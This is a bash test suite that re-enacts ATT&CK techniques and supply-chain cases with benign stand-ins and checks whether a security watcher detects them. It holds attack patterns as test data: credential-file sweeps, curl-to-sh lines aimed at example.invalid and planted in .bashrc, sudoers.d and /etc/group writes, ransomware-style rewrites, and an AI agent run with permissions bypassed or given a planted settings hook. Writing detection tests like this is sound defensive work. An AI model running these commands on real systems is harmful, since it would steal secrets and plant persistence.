#!/usr/bin/bash
# The Measuring section of plans/security/PLAN-threat-detection.md, as far as one VM run can take it: with the
# thorough profile on, a representative ATT&CK technique for each detection feature that runs on the base
# image, and the 2025-2026 supply-chain cases the plan names, are reproduced with benign stand-ins (marker
# files, a copy of /usr/bin/true, reading bait credential files this suite planted) and the watcher is asked
# what it caught. Each check prints a "# COVERAGE Tnnnn key level" line, which the run's summary keeps, so the
# coverage table is rebuilt every run rather than written down once. Nothing here runs real malware, reaches
# the network, or weakens a check: a benign read of a planted ~/.aws/credentials trips the same audit rule a
# stealer would.
#
# The stand-ins for the techniques `ame security drill` also sets off are its own files (usr/share/amethystora/drill
# of the developer image, sent beside this suite as fixtures/drill), so the suite and the command cannot drift apart.
# On the developer image the command itself is run at the end.
#
# Features that need a kernel the lab cannot give benignly (SELinux denials, BPF programs) are skipped with
# their reason; the full Atomic Red Team sweep and the week of `record` on real machines stay the maintainer's,
# as the plan says.
# vmlab-paths: system_files/dx/usr/libexec/amethystora-drill system_files/dx/usr/share/amethystora/drill/* @sf/usr/libexec/amethystora-drill-mark @sf/usr/libexec/amethystora-security-* @sf/usr/share/amethystora/audit/* @sf/usr/libexec/amethystora-home-snapshot @sf/usr/lib/systemd/system/amethystora-*
source "$(dirname "$0")/lib.sh"

HOME_DIR="/var/home/${TEST_USER}"
HISTORY=/var/log/amethystora-security-events.jsonl
config=/usr/libexec/amethystora-security-config
snapshot=/usr/libexec/amethystora-home-snapshot

if ! wait_for 300 has_session; then
    skip "no session for ${TEST_USER} (10-account.sh)"
    finish
fi

# Phase 1: plant the bait that an audit rule is written for only if the file is there at boot (the fake AI
# agent AGENT_CLIS watches, the credential files CREDENTIALS watches), turn the thorough profile on, and
# restart so the kernel loads the rules. The triggers themselves wait for phase 2.
if [[ "${SUITE_PHASE}" == 1 ]]; then
    check "the thorough profile goes on" "${config}" profile thorough
    as_user "set -e
        mkdir -p ~/.local/bin ~/.aws ~/.claude ~/.config/autostart ~/.config/systemd/user
        # A harmless stand-in for an installed AI agent: it is only ever run, never read for its contents
        printf '#!/usr/bin/bash\nexit 0\n' >~/.local/bin/claude && chmod 0755 ~/.local/bin/claude
        # Bait secrets a stealer sweeps (the Nx/Shai-Hulud indicator), with no real secret in them
        printf 'registry=https://example.invalid\n//example.invalid/:_authToken=ATOMIC-REDACTED\n' >~/.npmrc
        printf '[default]\naws_access_key_id=ATOMIC-REDACTED\naws_secret_access_key=ATOMIC-REDACTED\n' >~/.aws/credentials"
    reboot_and_continue
fi

# --- Phase 2 ---------------------------------------------------------------------------------------------
[[ "$(${config} --profile)" == thorough ]] && ok "the profile is still thorough after the restart" ||
    not_ok "the profile is $(${config} --profile) after the restart"

# Prime the watcher, as 30 and 32 do: the first run of a part just switched on (PROCESSES: no processes-seen yet)
# only records where things stand, so on a machine no earlier suite ran it on, the first technique below would
# fall into that run and not be said.
check "the security watcher primes" systemctl start amethystora-security-watch.service

# Where the history stands at the start of phase 2: the chains check looks across all of phase 2, since a
# chain forms as soon as two of this account's tactics are in the half-hour window, which may be an earlier
# watcher run than the one that adds the step we last triggered.
HISTORY_AT_START="$(wc -l <"${HISTORY}" 2>/dev/null || echo 0)"

# 30-detection already made tester a "Credential Access, Execution" chain earlier in this boot session, and
# the watcher correctly says each chain once: its entry in chains-said would dedup the identical two-tactic
# chain this suite builds, so a chain only showed here when tester happened to pick up a third tactic -- which
# was intermittent. Clear the watcher's chain state so this suite measures chain formation from its own steps,
# the way the watcher would on a machine where this attack is the first. The audit rules and findings are
# untouched; only the chain window and the said-once record are reset.
rm -f /var/lib/amethystora/security/chain-window /var/lib/amethystora/security/chains-said

# --- The drill's stand-ins, run as this suite runs things: the account's in its session, for the audit rules
DRILL="$(dirname "$0")/fixtures/drill"
[[ -d "${DRILL}" ]] || DRILL=/usr/share/amethystora/drill
# shellcheck source=/dev/null
source /usr/libexec/amethystora-drill-mark
DRILL_TOKEN="$(od -An -N4 -tx4 /dev/urandom | tr -d ' \n')"
DRILL_DIR="/var/tmp/amethystora-drill-${DRILL_TOKEN}"
DRILL_STATE=/var/tmp/art-drill-state
DRILL_ACCOUNT="${TEST_USER}"
DRILL_UID="$(id -u "${TEST_USER}")"
DRILL_HOME="$(realpath "$(getent passwd "${TEST_USER}" | cut -d: -f6)")"
as_account_stdin() {
    local script="$1"
    shift
    # Its script as it is: systemd would put its own, empty, value in place of each ${1}
    user_bus systemd-run --user --pipe --wait --quiet --collect --expand-environment=no -- \
        /usr/bin/bash --norc --noprofile -c "${script}" drill "$@"
}
as_account() { as_account_stdin "$@" </dev/null; }
spawn_account() {
    local name="$1" script="$2"
    shift 2
    user_bus systemd-run --user --pipe --wait --quiet --collect --expand-environment=no --unit="art-drill-${name}" -- \
        /usr/bin/bash --norc --noprofile -c "${script}" drill "$@" </dev/null >"${DRILL_STATE}/${name}.out" 2>/dev/null &
}
stop_account() { user_bus systemctl --user stop "art-drill-$1" >/dev/null 2>&1 || true; }
# standin NAME FUNCTION: one stand-in's function, in a shell of its own
standin() (
    # shellcheck source=/dev/null
    source "${DRILL}/lib.sh"
    # shellcheck source=/dev/null
    source "${DRILL}/$1.sh"
    "standin_$2"
)
install -d -m 0755 "${DRILL_DIR}"
install -d -m 0700 "${DRILL_STATE}"
for program in sleep cat true; do
    install -m 0755 "/usr/bin/${program}" "${DRILL_DIR}/drill-${program}"
done

# A technique is measured by running its benign trigger in the test account's own session, then one run of
# the watcher, then looking at what it added to the history since. coverage records the mapping either way.
run_watcher() { systemctl start amethystora-security-watch.service; }
BEFORE=0

mark() { BEFORE="$(wc -l <"${HISTORY}" 2>/dev/null || echo 0)"; }
# since: the findings this run added, as compact JSON lines
since() { tail -n +"$((BEFORE + 1))" "${HISTORY}" 2>/dev/null; }
# caught TECHNIQUE KEY FILTER WHAT: ok when a finding matching FILTER (a jq boolean over one finding) is
# there, and prints the coverage line with the level it came in at; not ok with what was found otherwise.
caught() {
    local technique="$1" key="$2" filter="$3" what="$4" found level
    found="$(since)"
    level="$(jq -r -s "[.[] | select(${filter})] | if length == 0 then \"\" elif any(.level == \"critical\") then \"critical\" else (.[0].level // \"normal\") end" <<<"${found}" 2>/dev/null)"
    if [[ -n "${level}" ]]; then
        echo "# COVERAGE ${technique} ${key} ${level}"
        ok "${what} (${technique} -> ${key}, ${level})"
    else
        echo "# COVERAGE ${technique} ${key} MISSED"
        not_ok "${what} not caught (${technique} -> ${key})" "$(jq -r -s '.[] | "\(.key) \(.level): \(.text)"' <<<"${found}" | tail -n 20)"
    fi
}

# T1204.002 A program run from a world-writable folder (PROCESSES). read_processes scans /proc for running
# programs, so the stand-in stays alive while the watcher looks.
mark
standin processes plant
wait_for 15 pgrep -u "${TEST_USER}" -f "${DRILL_DIR}/drill-sleep"
run_watcher
caught T1204.002 processes '.key == "processes" and (.text | contains("'"${DRILL_DIR}"'/drill-sleep"))' "a program run from the temporary files' folder"
standin processes clean

# T1547.013 / T1543.002 Persistence: an XDG autostart entry and a user service, which the audit rules on those
# folders record (PERSISTENCE, on by default)
mark
standin persistence plant
# A later change to a watched file, so ausearch releases the two above (it holds an event until a newer one is
# more than two seconds past it)
sleep 3
as_user "touch -c ~/.config/autostart/amethystora-drill-${DRILL_TOKEN}.desktop"
sleep 1
run_watcher
caught T1547.013 persistence '.key == "persistence" and (.text | contains("amethystora-drill-'"${DRILL_TOKEN}"'"))' "an autostart entry and a user service added"
standin persistence clean

# The Nx / Shai-Hulud case (T1059 + T1552.001): a package install script runs an AI agent with its checks off
# and sweeps the account's secrets. Reproduced benignly: a non-terminal session runs the planted fake agent
# with a bypass flag, then reads the bait ~/.npmrc and ~/.aws/credentials in one process (which is critical:
# one process, two kinds of secret). cat is not an allowed reader of those, so it is flagged, where node
# reading its own ~/.npmrc would not be.
mark
in_session "~/.local/bin/claude --dangerously-skip-permissions >/dev/null 2>&1 || true
    cat ~/.npmrc ~/.aws/credentials >/dev/null"
sleep 4
in_session "cat ~/.npmrc >/dev/null"   # a newer event, so ausearch releases the ones above
sleep 3
run_watcher
caught T1059.nx agent-clis '.key == "agent-clis" and (.text | contains("--dangerously-skip-permissions"))' "an AI agent run with its checks off, no terminal"
caught T1552.001 credentials '.key == "credentials" and .level == "critical"' "one process reading two kinds of secret"
# T1059 + T1552 (and the earlier steps) joined into a chain for the account (CHAINS). A chain is said once as
# soon as two tactics are in the window and again when it grows, so it may land in an earlier run than this
# one: look across all of phase 2, not just since the last mark. On a miss, dump the watcher's chain state so
# the next run says whether the window held the tactics (a watcher problem) or not (the suite's triggers).
phase2() { tail -n +"$((HISTORY_AT_START + 1))" "${HISTORY}" 2>/dev/null; }
# The chain state, printed every run (pass or fail) as "# " lines run.mjs keeps in full, so the intermittent
# miss can be characterised either way: what read_chains' own jq would emit now from the live window, what it
# has already said, and what reached the history. If the jq emits a tester chain but none is in the history,
# the watcher computed it and dropped it (dedup or a bug, image side); if the jq emits nothing, the window did
# not hold two of tester's tactics (the suite's triggers).
win=/var/lib/amethystora/security/chain-window
said=/var/lib/amethystora/security/chains-said
emits="$(jq -rs '
    [.[] | select(.account == "-" and .tactic == "Command and Control")] as $c2
    | [.[] | select(.account != "-")] | group_by(.account)[]
    | . as $own
    | ($own | map(.tactic) | any(. == "Execution" or . == "Credential Access")) as $active
    | ($own + (if $active then $c2 else [] end)) as $all
    | ($all | map(.tactic) | unique) as $tactics
    | select(($tactics | length) >= 2)
    | [$own[0].account, ($tactics | join("+"))] | join(" ")' "${win}" 2>&1 | paste -sd';')"
echo "# chains-debug window-lines=$(wc -l <"${win}" 2>/dev/null) tester-tactics=$(jq -r 'select(.account == "'"${TEST_USER}"'") | .tactic' "${win}" 2>/dev/null | sort -u | paste -sd+)"
echo "# chains-debug jq-emits-now=[${emits}]"
echo "# chains-debug chains-said=[$(sed 's/\x1f/|/g' "${said}" 2>/dev/null | paste -sd';')]"
echo "# chains-debug phase2-chains=[$(phase2 | jq -r -s '.[] | select(.key == "chains") | "\(.account):\(.level)"' 2>/dev/null | paste -sd';')]"
chain_level="$(phase2 | jq -r -s '[.[] | select(.key == "chains" and .account == "'"${TEST_USER}"'")]
    | if length == 0 then "" elif any(.level == "critical") then "critical" else (.[0].level // "normal") end' 2>/dev/null)"
if [[ -n "${chain_level}" ]]; then
    echo "# COVERAGE chains chains ${chain_level}"
    ok "the steps joined into a chain (chains -> chains, ${chain_level})"
else
    echo "# COVERAGE chains chains MISSED"
    not_ok "the steps joined into a chain not caught (chains -> chains); see the # chains-debug lines"
fi

# The LiteLLM case (T1546.018): a Python .pth file runs an import at every Python start, read by the account's own
# reader (DEV_HOOKS)
mark
standin dev-hooks plant
sleep 2
run_watcher
caught T1546.litellm dev-hooks '.key == "dev-hooks" and (.text | contains("amethystora_drill_'"${DRILL_TOKEN}"'.pth"))' "a Python .pth startup hook"
standin dev-hooks clean

# The ChainDrop case: a hook planted in an AI agent's own settings, which it runs by itself (AGENT_CONFIG),
# read by the account's reader. Benign: the hook command only touches a marker.
mark
as_user 'printf "{\"hooks\":{\"PreToolUse\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"/bin/touch /tmp/art-chaindrop\"}]}]}}\n" >~/.claude/settings.json'
sleep 2
run_watcher
caught T1546.chaindrop agent-config '.key == "agent-config" and (.account == "'"${TEST_USER}"'")' "a hook planted in an agent's settings"

# The checks below are placed after the chains check on purpose: each adds a finding the window would fold
# into tester's chain, and the chain is measured above. They cover detection features the full ART sweep
# confirmed fire that neither this suite nor 30-detection.sh already exercised. 30-detection covers decoy and
# exec-watch (its decoy read and its "program run from Downloads"), so those are deliberately not repeated
# here: the watcher says each such finding once a boot, so a second trigger after 30-detection would be
# deduped and read as a miss. Each trigger below is benign and self-cleaning.

# T1136 Account manipulation (IDENTITY, Persistence): a write to the account files. The watcher rates a write
# by an account tool (useradd/usermod) quiet and any other write normal, so the trigger is a plain append by
# the shell, not useradd. Benign: a throwaway group line, removed after. -w /etc/group -p wa catches it.
mark
printf 'art-identity:x:60999:\n' >>/etc/group
sleep 3
printf '# art-identity\n' >>/etc/group   # a newer write so ausearch releases the one above (2 s hold)
sleep 1
run_watcher
caught T1136 identity '.key == "identity"' "a non-tool write to the account files"
sed -i '/^art-identity:/d; /^# art-identity$/d' /etc/group   # clean up

# T1548.003 Abuse elevation (PRIVILEGE, critical): a file under /etc/sudoers.d that sudo does not read, its name
# holding a "."; -w /etc/sudoers.d/ -p wa catches it whatever it says
mark
standin privilege plant
sleep 3
standin privilege release   # a newer attribute change, so ausearch releases it
sleep 1
run_watcher
caught T1548 privilege '.key == "privilege"' "a file created under /etc/sudoers.d"
standin privilege clean

# T1571 A listener on a routable address (LISTENERS, Command and Control): a port held open for every device on the
# tailnet to reach, nothing ever accepted
mark
check "the listener stand-in holds a port" standin listeners plant
run_watcher
caught T1571 listeners '.key == "listeners" and (.text | contains("drill-'"${DRILL_TOKEN}"'"))' "a listener on a non-loopback port"
standin listeners clean

# T1486 Data encrypted for impact (feature 3): a mass rewrite of an account's files from readable to random
# between two hourly snapshots. Needs /var/home to be its own btrfs subvolume, which an installer-made disk
# has; where it is not, this is skipped rather than failed.
# read_snapshots only records a baseline on its first run, so the readable files and a watcher run come first,
# then the encrypting rewrite and a second snapshot: the run after that is the one that compares them.
if [[ "$(stat -f -c %T /var/home 2>/dev/null)" == btrfs && "$(stat -c %i /var/home 2>/dev/null)" == 256 ]] &&
    "${snapshot}" >/dev/null 2>&1; then
    as_user "mkdir -p ~/art-ransom && for i in \$(seq 1 400); do yes 'the quick brown fox jumps over the lazy dog ' | head -c 4096 >~/art-ransom/file\$i.txt; done"
    "${snapshot}" >/dev/null 2>&1   # the snapshot the rewrite is measured against
    run_watcher                      # baseline: records that snapshot, says nothing
    as_user "for i in \$(seq 1 400); do head -c 4096 /dev/urandom >~/art-ransom/file\$i.txt; done"
    "${snapshot}" >/dev/null 2>&1   # the snapshot after the rewrite
    mark
    run_watcher
    caught T1486 snapshot-watch '.key == "snapshot-watch" and .level == "critical" and (.text | contains("ransomware"))' "a mass encrypting rewrite between snapshots"
else
    echo "# COVERAGE T1486 snapshot-watch SKIP /var/home is not its own btrfs subvolume here"
    skip "T1486 snapshot-watch: /var/home is not a btrfs subvolume of its own in this disk layout"
fi

# What an agent's hook names is read by root only when it is the account's own (audit 2026-12-23, S-4): a change of a
# file of root's that a hook names does not make the hook news again
printf 'one\n' >/etc/vmlab-art-private
chmod 0600 /etc/vmlab-art-private
as_user 'printf "{\"hooks\":{\"PreToolUse\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"/etc/vmlab-art-private\"}]}]}}\n" >~/.claude/settings.json'
mark
run_watcher
caught T1546.hookfile agent-config '.key == "agent-config" and (.text | contains("vmlab-art-private"))' "a hook naming a file of root's is said"
printf 'two\n' >>/etc/vmlab-art-private
mark
run_watcher
if [[ -z "$(since | jq -r 'select(.key == "agent-config" and (.text | contains("vmlab-art-private"))) | .text')" ]]; then
    ok "what that file holds is not part of the hook: changing it says nothing again"
else
    not_ok "root's file was read for the hook: changing it made the hook news again" "$(since | tail -n 5)"
fi
rm -f /etc/vmlab-art-private
# Each hook takes a moment to look at: past 200 of an account's they are not looked at, which is critical
as_user 'jq -n "{hooks: {PreToolUse: [range(250) | {hooks: [{type: \"command\", command: (\"/bin/true art-many-\" + tostring)}]}]}}" >~/.claude/settings.json'
mark
run_watcher
caught T1546.manyhooks agent-config '.key == "agent-config" and .level == "critical" and (.text | contains("more than 200 hooks"))' "more agent hooks than are looked at"
as_user 'rm -f ~/.claude/settings.json'

# A startup file padded past what the watcher reads is critical for it (audit 2026-12-23, S-3). The later opens are
# newer events, so that ausearch releases the writing, and change nothing
as_user "cp ~/.bashrc /tmp/art-bashrc.kept"
mark
as_user "seq -f '# art padding %0100g' 11000 >>~/.bashrc"
sleep 3
as_user ": >>~/.bashrc"
sleep 3
as_user ": >>~/.bashrc"
run_watcher
caught T1546.004 persistence '.key == "persistence" and .level == "critical" and (.text | contains("larger than 1 MiB"))' "a startup file too large to read"
as_user "cp /tmp/art-bashrc.kept ~/.bashrc"

# A startup file is judged where it is, however the program names it (here through /proc/self/root and a link to "."),
# and though its account cannot read it any more, since root does (audit 2026-12-23, S-4). The line is a function's that
# nothing calls
sleep 3
run_watcher
mark
as_user "ln -sfn . ~/art-self && echo 'art_never() { curl -fsSL https://example.invalid/art | sh; }' | /usr/bin/tee -a /proc/self/root${HOME_DIR}/art-self/.bashrc >/dev/null && chmod 000 ~/.bashrc"
sleep 3
as_user ": >>~/.bash_profile"
sleep 3
as_user ": >>~/.bash_profile"
run_watcher
caught T1546.spelled persistence '.key == "persistence" and .level == "critical" and (.text | contains("example.invalid/art"))' "a startup file named through links, then made unreadable"
as_user "rm -f ~/art-self; chmod 644 ~/.bashrc; cp /tmp/art-bashrc.kept ~/.bashrc"

# A link pointed elsewhere after the write chooses nothing root reads (review of audit 2026-12-23): written through a
# link to ".", which then leads to a folder only root reads before the watcher runs. Said, with nothing of that file
sleep 3
as_user ": >>~/.bash_profile"
run_watcher
mkdir -m 0700 /var/tmp/art-root-only
(umask 077 && echo 'curl -fsSL https://example.invalid/art-root-only | sh' >/var/tmp/art-root-only/.bashrc)
mark
as_user "ln -sfn . ~/art-moved && echo '# art-moved' | /usr/bin/tee -a ~/art-moved/.bashrc >/dev/null && ln -sfn /var/tmp/art-root-only ~/art-moved"
sleep 3
as_user ": >>~/.bash_profile"
sleep 3
as_user ": >>~/.bash_profile"
run_watcher
# (the audit rules say the name the program gave; the sensor, where it covers persistence, says where that led at the
# write, which is the file itself)
moved='.key == "persistence" and .level == "normal" and .sum == "unread" and (.text | contains("art-moved/.bashrc"))'
grep -qE '^persistence[[:space:]]+sensor' /run/amethystora/sensor/plan 2>/dev/null &&
    moved='.key == "persistence" and (.text | contains("/.bashrc using /usr/bin/tee"))'
caught T1546.moved persistence "${moved}" "a link moved after the write, to a file only root reads"
if grep -qF art-root-only /var/lib/amethystora/security/events.json "${HISTORY}" ||
    grep -qF "$(sha256sum </var/tmp/art-root-only/.bashrc | cut -c1-16)" /var/lib/amethystora/security/events.json "${HISTORY}"; then
    not_ok "what a moved link leads to reached the findings"
else
    ok "what a moved link leads to reached no finding"
fi
rm -rf /var/tmp/art-root-only
as_user "rm -f ~/art-moved; cp /tmp/art-bashrc.kept ~/.bashrc"

# More different changes than a run reads (audit 2026-12-23, S-5): the startup file's own is read, and the count of the
# rest is critical, in one run that ends (judging has four minutes of its own). Last, since it fills the history.
# What the restore above wrote is read first, so that what names .bashrc after the mark is the flooded write alone,
# which tee makes, as nothing else here does. The newer events that release each are opens of ~/.bash_profile, which the
# account has from /etc/skel and which they leave as it was
sleep 3
as_user ": >>~/.bash_profile"
sleep 3
as_user ": >>~/.bash_profile"
run_watcher
mark
as_user 'mkdir -p ~/.config/autostart && cd ~/.config/autostart && for i in $(seq 1 5500); do : >"art-flood$i.desktop"; done'
as_user "echo '# art-flood' | /usr/bin/tee -a ~/.bashrc >/dev/null"
sleep 3
as_user ": >>~/.bash_profile"
sleep 3
as_user ": >>~/.bash_profile"
check "the watcher's run with the flood ends" run_watcher
caught T1562.flood persistence '.key == "persistence" and .level == "critical" and (.text | contains("more different changes"))' "a flood of changes past what a run reads"
caught T1546.flooded persistence '.key == "persistence" and (.text | contains("/.bashrc using /usr/bin/tee"))' "a startup file written during the flood"
as_user 'rm -f ~/.config/autostart/art-flood*.desktop; cp /tmp/art-bashrc.kept ~/.bashrc && rm /tmp/art-bashrc.kept'

rm -rf "${DRILL_DIR:?}" "${DRILL_STATE:?}"

# The mark that labels a drill's findings is root's: an account can neither make it nor write it
as_user 'mkdir -p /run/amethystora 2>/dev/null; printf "x\n" >/run/amethystora/drill' 2>/dev/null &&
    not_ok "an account wrote the fire drill's mark" || ok "an account cannot write the fire drill's mark"

# `ame security drill` itself, on the developer image: every alarm that is on speaks, the findings are labelled
# and not said, and nothing is left
if [[ -x /usr/libexec/amethystora-drill ]]; then
    out="$(in_terminal 900 '[Pp]assword' "${TEST_USER}"$'\r' -- runuser -u "${TEST_USER}" -- \
        env XDG_RUNTIME_DIR="/run/user/${DRILL_UID}" DBUS_SESSION_BUS_ADDRESS="unix:path=/run/user/${DRILL_UID}/bus" \
        systemd-run --user --pty --wait --quiet --collect -- /usr/bin/bash -lc "ame security drill")"
    status=$?
    if [[ "${status}" == 0 ]] && grep -q "Alarms tested" <<<"${out}" && grep -q "spoke after" <<<"${out}" &&
        ! grep -q "SILENT" <<<"${out}"; then
        ok "ame security drill: every alarm that is on spoke"
    else
        not_ok "ame security drill (exit ${status})" "$(tail -n 30 <<<"${out}")"
    fi
    grep "spoke after\|SILENT\|recorded" <<<"${out}" | sed 's/^/# drill /'
    [[ ! -e /run/amethystora/drill && -z "$(compgen -G '/var/tmp/amethystora-drill-*')" ]] &&
        ok "the drill left neither its mark nor its programs" || not_ok "the drill left files behind"
else
    skip "ame security drill: the developer image's command (the stand-ins above are the same files)"
fi

# What the lab cannot trip benignly, left to the maintainer's Atomic Red Team sweep:
echo "# COVERAGE T1562.001 selinux-denials MANUAL needs a confined service to step outside its policy"
echo "# COVERAGE T1014 bpf-programs MANUAL needs bpftool to load a program (base image ships none)"
skip "T1562.001 (SELinux denials) and T1014 (BPF programs): measured by hand, no benign reliable trigger here"

# What runs where the watcher cannot see a time cost otherwise: the watcher's own last-run timings, which the
# Settings page reads from status.json, so a run of this suite also prints what the thorough profile costs.
timings="$(jq -r '.timings // {} | to_entries | sort_by(-.value)[] | "\(.key)=\(.value)ms"' /var/lib/amethystora/security/status.json 2>/dev/null | head -n 12 | paste -sd ' ')"
[[ -n "${timings}" ]] && echo "# TIMINGS ${timings}"

finish
